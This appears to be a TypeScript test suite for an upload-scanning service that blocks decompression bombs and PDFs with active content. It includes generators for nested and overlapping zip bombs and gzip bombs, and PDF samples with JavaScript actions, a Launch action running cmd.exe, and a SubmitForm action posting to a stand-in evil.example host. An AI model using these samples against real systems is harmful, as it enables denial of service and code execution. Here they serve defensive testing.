import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import { Readable } from "node:stream";
import test from "node:test";
import { deflateRawSync, deflateSync, gzipSync } from "node:zlib";

import { createLogger } from "winston";

import { loadConfig } from "../src/config.js";
import {
  DEFAULT_CONTENT_POLICY_LIMITS,
  captureStream,
  inspectContent,
  sniff,
  type ContentPolicyLimits,
} from "../src/content-policy.js";
import { ScanProcessor } from "../src/scan-processor.js";
import type {
  AntivirusScanner,
  ObjectStore,
  ResultHandler,
  ScanEvent,
  ScanPayload,
} from "../src/types.js";

interface ZipMember {
  name: string;
  data: Buffer;
  store?: boolean;
}

/**
 * Builds a ZIP archive with a central directory.
 *
 * @param members - Files to add.
 * @param options - `overlap` makes every central entry reference the first local header.
 * @returns Archive bytes.
 */
function zip(
  members: ZipMember[],
  options: { overlap?: boolean } = {},
): Buffer {
  const locals: Buffer[] = [];
  const centrals: Buffer[] = [];
  let offset = 0;
  const offsets: number[] = [];
  const records = members.map((member) => {
    const name = Buffer.from(member.name);
    const body = member.store ? member.data : deflateRawSync(member.data);
    const local = Buffer.alloc(30);
    local.writeUInt32LE(0x04034b50, 0);
    local.writeUInt16LE(20, 4);
    local.writeUInt16LE(member.store ? 0 : 8, 8);
    local.writeUInt32LE(body.length, 18);
    local.writeUInt32LE(member.data.length, 22);
    local.writeUInt16LE(name.length, 26);
    offsets.push(offset);
    locals.push(local, name, body);
    offset += 30 + name.length + body.length;
    return { name, body, member };
  });
  records.forEach(({ name, body, member }, index) => {
    const central = Buffer.alloc(46);
    central.writeUInt32LE(0x02014b50, 0);
    central.writeUInt16LE(20, 4);
    central.writeUInt16LE(20, 6);
    central.writeUInt16LE(member.store ? 0 : 8, 10);
    central.writeUInt32LE(body.length, 20);
    central.writeUInt32LE(member.data.length, 24);
    central.writeUInt16LE(name.length, 28);
    central.writeUInt32LE(options.overlap ? offsets[0]! : offsets[index]!, 42);
    centrals.push(central, name);
  });
  const directory = Buffer.concat(centrals);
  const end = Buffer.alloc(22);
  end.writeUInt32LE(0x06054b50, 0);
  end.writeUInt16LE(members.length, 8);
  end.writeUInt16LE(members.length, 10);
  end.writeUInt32LE(directory.length, 12);
  end.writeUInt32LE(offset, 16);
  return Buffer.concat([...locals, directory, end]);
}

/**
 * Builds a recursive archive like the VAPT retest sample: each level holds
 * nine copies of the level below.
 *
 * @param depth - Levels of nesting.
 * @returns Archive bytes.
 */
function nestedBomb(depth: number): Buffer {
  let current = zip([{ name: "0.txt", data: Buffer.alloc(1024 * 1024) }]);
  for (let level = 1; level < depth; level += 1) {
    const copy = current;
    current = zip(
      Array.from({ length: 9 }, (_value, index) => ({
        name: `${level} - Copy (${index}).zip`,
        data: copy,
      })),
    );
  }
  return current;
}

/**
 * Builds a minimal PDF from object bodies (stream objects pass raw bytes).
 *
 * @param objects - Object bodies in order, numbered from 1.
 * @param trailer - Extra trailer entries.
 * @returns PDF bytes.
 */
function pdf(objects: (string | Buffer)[], trailer = ""): Buffer {
  const parts: Buffer[] = [
    Buffer.from("%PDF-1.7\n%\xe2\xe3\xcf\xd3\n", "latin1"),
  ];
  objects.forEach((body, index) => {
    parts.push(Buffer.from(`${index + 1} 0 obj\n`, "latin1"));
    parts.push(typeof body === "string" ? Buffer.from(body, "latin1") : body);
    parts.push(Buffer.from("\nendobj\n", "latin1"));
  });
  parts.push(
    Buffer.from(
      `trailer\n<< /Root 1 0 R /Size ${objects.length + 1} ${trailer} >>\n%%EOF\n`,
      "latin1",
    ),
  );
  return Buffer.concat(parts);
}

/**
 * Builds a stream object body.
 *
 * @param dictionary - Dictionary entries without the angle brackets.
 * @param data - Stream data.
 * @returns Object body bytes.
 */
function streamObject(dictionary: string, data: Buffer): Buffer {
  return Buffer.concat([
    Buffer.from(
      `<< ${dictionary} /Length ${data.length} >>\nstream\n`,
      "latin1",
    ),
    data,
    Buffer.from("\nendstream", "latin1"),
  ]);
}

const catalog = "<< /Type /Catalog /Pages 2 0 R >>";
const pages = "<< /Type /Pages /Kids [] /Count 0 >>";

const small: ContentPolicyLimits = {
  ...DEFAULT_CONTENT_POLICY_LIMITS,
  maxExpandedBytes: 64 * 1024 * 1024,
  ratioCheckMinBytes: 1024 * 1024,
  maxCompressionRatio: 100,
};

void test("sniffs ZIP, gzip, and PDF headers and ignores other content", () => {
  assert.equal(sniff(zip([{ name: "a.txt", data: Buffer.from("a") }])), "zip");
  assert.equal(sniff(gzipSync("hello")), "gzip");
  assert.equal(sniff(Buffer.from("junk\n%PDF-1.4\n")), "pdf");
  assert.equal(sniff(Buffer.from("plain text")), undefined);
  assert.equal(sniff(Buffer.from([0xff, 0xd8, 0xff, 0xe0])), undefined);
});

void test("allows ordinary archives, including moderately nested ones", async () => {
  const library = zip([
    {
      name: "META-INF/MANIFEST.MF",
      data: Buffer.from("Manifest-Version: 1.0\n"),
    },
    { name: "App.class", data: Buffer.from("cafebabe".repeat(500)) },
  ]);
  const project = zip([
    {
      name: "src/index.js",
      data: Buffer.from("console.log('hi');\n".repeat(200)),
    },
    { name: "lib/app.jar", data: library },
  ]);
  const submission = zip([
    { name: "README.md", data: Buffer.from("# Submission\n") },
    { name: "project.zip", data: project, store: true },
  ]);
  assert.deepEqual(await inspectContent(submission), { blocked: false });
});

void test("allows archives with thousands of small files", async () => {
  const members = Array.from({ length: 3000 }, (_value, index) => ({
    name: `node_modules/pkg${index % 100}/f${index}.js`,
    data: Buffer.from(`module.exports = ${index};\n`),
  }));
  assert.equal((await inspectContent(zip(members))).blocked, false);
});

void test("blocks recursive archive bombs like the VAPT retest sample", async () => {
  const verdict = await inspectContent(nestedBomb(8));
  assert.equal(verdict.blocked, true);
  assert.match(
    verdict.blocked ? verdict.reason : "",
    /levels deep|decompression bomb/,
  );
});

void test("blocks shallow archives whose expansion exceeds the budget", async () => {
  const verdict = await inspectContent(nestedBomb(4), {
    ...DEFAULT_CONTENT_POLICY_LIMITS,
    maxExpandedBytes: 100 * 1024 * 1024,
  });
  assert.equal(verdict.blocked, true);
  assert.match(verdict.blocked ? verdict.reason : "", /expands beyond/);
});

void test("blocks single members with an extreme compression ratio", async () => {
  const verdict = await inspectContent(
    zip([{ name: "zeros.bin", data: Buffer.alloc(8 * 1024 * 1024) }]),
    small,
  );
  assert.equal(verdict.blocked, true);
  assert.match(verdict.blocked ? verdict.reason : "", /compression ratio/);
});

void test("blocks overlapping-entry zip bombs", async () => {
  const members = Array.from({ length: 3 }, (_value, index) => ({
    name: `${index}.txt`,
    data: Buffer.from("x".repeat(100)),
  }));
  const verdict = await inspectContent(zip(members, { overlap: true }));
  assert.equal(verdict.blocked, true);
  assert.match(verdict.blocked ? verdict.reason : "", /overlapping/);
});

void test("blocks archives with too many entries", async () => {
  const members = Array.from({ length: 11 }, (_value, index) => ({
    name: `${index}.txt`,
    data: Buffer.from("x"),
  }));
  const verdict = await inspectContent(zip(members), {
    ...DEFAULT_CONTENT_POLICY_LIMITS,
    maxArchiveEntries: 10,
  });
  assert.equal(verdict.blocked, true);
});

void test("blocks gzip decompression bombs", async () => {
  const verdict = await inspectContent(
    gzipSync(Buffer.alloc(8 * 1024 * 1024)),
    small,
  );
  assert.equal(verdict.blocked, true);
});

void test("does not block unreadable archives that ClamAV already scanned", async () => {
  const truncated = zip([{ name: "a.txt", data: Buffer.from("abc") }]).subarray(
    0,
    40,
  );
  const verdict = await inspectContent(truncated);
  assert.equal(verdict.blocked, false);
});

void test("allows PDFs without active content, even when binary data resembles a name", async () => {
  const image = Buffer.concat([
    Buffer.from([0xff, 0xd8, 0xff]),
    Buffer.from(" /JS /JavaScript /Launch ", "latin1"),
    Buffer.from([0xff, 0xd9]),
  ]);
  const document = pdf([
    catalog,
    pages,
    streamObject(
      "/Type /XObject /Subtype /Image /Filter /DCTDecode /Width 1 /Height 1",
      image,
    ),
    "<< /Type /Annot /Subtype /Link /A << /S /URI /URI (https://en.wikipedia.org/wiki/JavaScript) >> >>",
    "<< /Title (Notes on /JS \\) and (nested /Launch) strings) >> % /JavaScript in a comment",
  ]);
  assert.deepEqual(await inspectContent(document), { blocked: false });
});

void test("blocks PDFs with JavaScript actions, like the VAPT retest sample", async () => {
  const document = pdf([
    "<< /Type /Catalog /Pages 2 0 R /OpenAction 3 0 R >>",
    pages,
    "<< /Type /Action /S /JavaScript /JS (app.alert\\('XSS'\\)) >>",
  ]);
  const verdict = await inspectContent(document);
  assert.equal(verdict.blocked, true);
  assert.match(verdict.blocked ? verdict.reason : "", /JavaScript/);
});

void test("blocks PDFs that hide action names with #xx escapes", async () => {
  const document = pdf([
    "<< /Type /Catalog /Pages 2 0 R /AA << /O 3 0 R >> >>",
    pages,
    "<< /S /J#61va#53cript /J#53 (this.print\\(\\)) >>",
  ]);
  assert.equal((await inspectContent(document)).blocked, true);
});

void test("an unterminated string cannot hide later objects", async () => {
  const document = pdf([
    catalog,
    "<< /Type /Pages /Kids [] /Count 0 /Junk (never closed >>",
    "<< /S /JavaScript /JS 4 0 R >>",
  ]);
  assert.equal((await inspectContent(document)).blocked, true);
});

void test("blocks Launch and SubmitForm actions", async () => {
  for (const action of [
    "/Launch /F (cmd.exe)",
    "/SubmitForm /F (https://evil.example)",
  ]) {
    const document = pdf([catalog, pages, `<< /S ${action} >>`]);
    assert.equal((await inspectContent(document)).blocked, true, action);
  }
});

void test("finds JavaScript inside compressed object streams", async () => {
  const objects = deflateSync(
    Buffer.from(
      "4 0 5 40 << /S /JavaScript /JS (app.alert\\(1\\)) >> << /Type /Font >>",
      "latin1",
    ),
  );
  const document = pdf([
    catalog,
    pages,
    streamObject("/Type /ObjStm /N 2 /First 8 /Filter /FlateDecode", objects),
  ]);
  const verdict = await inspectContent(document);
  assert.equal(verdict.blocked, true);
});

void test("allows compressed object streams without active content", async () => {
  const objects = deflateSync(
    Buffer.from(
      "4 0 5 30 << /Type /Font /Subtype /Type1 >> << /Type /Page >>",
      "latin1",
    ),
  );
  const document = pdf([
    catalog,
    pages,
    streamObject("/Type /ObjStm /N 2 /First 8 /Filter [/FlateDecode]", objects),
  ]);
  assert.deepEqual(await inspectContent(document), { blocked: false });
});

void test("rejects object streams that cannot be inspected", async () => {
  const hex = Buffer.from(
    Buffer.from("<< /S /JavaScript >>", "latin1").toString("hex") + ">",
    "latin1",
  );
  const encoded = pdf([
    catalog,
    pages,
    streamObject("/Type /ObjStm /N 1 /First 4 /Filter /ASCIIHexDecode", hex),
  ]);
  assert.equal((await inspectContent(encoded)).blocked, true);

  const encrypted = pdf(
    [
      catalog,
      pages,
      streamObject(
        "/Type /ObjStm /N 1 /First 4 /Filter /FlateDecode",
        Buffer.from("x"),
      ),
      "<< /Filter /Standard /V 4 /R 4 >>",
    ],
    "/Encrypt 4 0 R",
  );
  assert.equal((await inspectContent(encrypted)).blocked, true);
});

/** Reads a PDF fixture generated with qpdf (pikepdf), see test/fixtures/README.md. */
const fixture = (name: string) =>
  readFileSync(new URL(`./fixtures/${name}.pdf`, import.meta.url));

void test("decrypts permission-protected PDFs to inspect their object streams", async () => {
  for (const cipher of ["rc4-40", "rc4-128", "aes-128", "aes-256"]) {
    assert.deepEqual(
      await inspectContent(fixture(`encrypted-${cipher}-clean`)),
      { blocked: false },
      cipher,
    );
    const verdict = await inspectContent(
      fixture(`encrypted-${cipher}-javascript`),
    );
    assert.equal(verdict.blocked, true, cipher);
    assert.match(verdict.blocked ? verdict.reason : "", /JavaScript/, cipher);
  }
});

void test("blocks encrypted object streams that need a user password", async () => {
  const verdict = await inspectContent(
    fixture("encrypted-user-password-javascript"),
  );
  assert.equal(verdict.blocked, true);
});

void test("blocks a JavaScript PDF inside an archive", async () => {
  const document = pdf([
    catalog,
    pages,
    "<< /S /JavaScript /JS (app.alert\\(1\\)) >>",
  ]);
  const archive = zip([{ name: "docs/spec.pdf", data: document }]);
  const verdict = await inspectContent(archive);
  assert.equal(verdict.blocked, true);
  assert.match(verdict.blocked ? verdict.reason : "", /docs\/spec\.pdf/);
});

void test("captureStream retains sniffed formats only and forwards every byte", async () => {
  const archive = zip([{ name: "a.txt", data: Buffer.alloc(200_000, 1) }]);
  const capture = captureStream(
    Readable.from([archive.subarray(0, 10), archive.subarray(10)]),
  );
  const forwarded: Buffer[] = [];
  for await (const chunk of capture.stream) forwarded.push(chunk as Buffer);
  assert.deepEqual(Buffer.concat(forwarded), archive);
  assert.equal(capture.type(), "zip");
  assert.deepEqual(capture.content(), archive);

  const text = captureStream(Readable.from([Buffer.from("hello world")]));
  for await (const chunk of text.stream) void chunk;
  assert.equal(text.type(), undefined);
  assert.equal(text.content(), undefined);
});

/** Runs one scan through ScanProcessor with a clean ClamAV double. */
async function processBody(
  body: Buffer,
  environment: Record<string, string> = {},
) {
  const config = loadConfig({
    AWS_REGION: "us-east-1",
    KAFKA_URL: "localhost:9092",
    ...environment,
  });
  const scanner: AntivirusScanner = {
    async ping() {},
    async scan(stream) {
      for await (const chunk of stream) void chunk;
      return false;
    },
  };
  const store = {
    getMetadata: () => Promise.resolve({ contentLength: body.length }),
    openReadStream: () => Promise.resolve(Readable.from([body])),
    copy: () => Promise.resolve(),
    delete: () => Promise.resolve(),
  } as unknown as ObjectStore;
  let handled: ScanPayload | undefined;
  const results = {
    handle: (payload: ScanPayload) => {
      handled = payload;
      return Promise.resolve({ cleanup: () => Promise.resolve() });
    },
  } as unknown as ResultHandler;
  const event: ScanEvent = {
    "mime-type": "application/json",
    originator: "test-suite",
    payload: {
      callbackOption: "no-callback",
      cleanDestinationBucket: "clean-bucket",
      fileName: "file",
      moveFile: true,
      quarantineDestinationBucket: "quarantine-bucket",
      url: "s3://source-bucket/file",
    },
    timestamp: "2026-12-16T00:00:00.000Z",
    topic: "avscan.action.scan",
  };
  const processor = new ScanProcessor(
    config,
    store,
    scanner,
    results,
    createLogger({ silent: true }),
  );
  await processor.process(event);
  return handled;
}

void test("ScanProcessor quarantines content-policy violations that ClamAV passes", async () => {
  const document = pdf([
    catalog,
    pages,
    "<< /S /JavaScript /JS (app.alert\\(1\\)) >>",
  ]);
  assert.equal((await processBody(document))?.isInfected, true);
  assert.equal((await processBody(nestedBomb(8)))?.isInfected, true);
  assert.equal(
    (await processBody(Buffer.from("plain text")))?.isInfected,
    false,
  );
  assert.equal(
    (await processBody(zip([{ name: "a.txt", data: Buffer.from("ok") }])))
      ?.isInfected,
    false,
  );
  assert.equal(
    (await processBody(document, { CONTENT_POLICY_ENABLED: "false" }))
      ?.isInfected,
    false,
  );
});
